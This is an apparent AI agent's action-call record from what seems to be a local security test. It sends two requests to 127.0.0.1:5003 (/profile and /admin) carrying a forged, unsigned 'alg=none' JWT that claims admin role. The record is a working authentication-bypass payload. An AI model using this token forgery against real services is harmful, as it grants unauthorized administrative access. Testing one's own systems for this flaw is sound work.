# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"profile_admin_token","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0."},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"用伪造 alg=none admin token 访问 /profile","tool_name":"do_http_request"},{"identifier":"admin_path_forged","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0."},"timeout":10,"url":"http://127.0.0.1:5003/admin"},"reason":"用伪造 token 探测 /admin 受保护资源","tool_name":"do_http_request"}],"identifier":"test_forged_admin_jwt"}
```

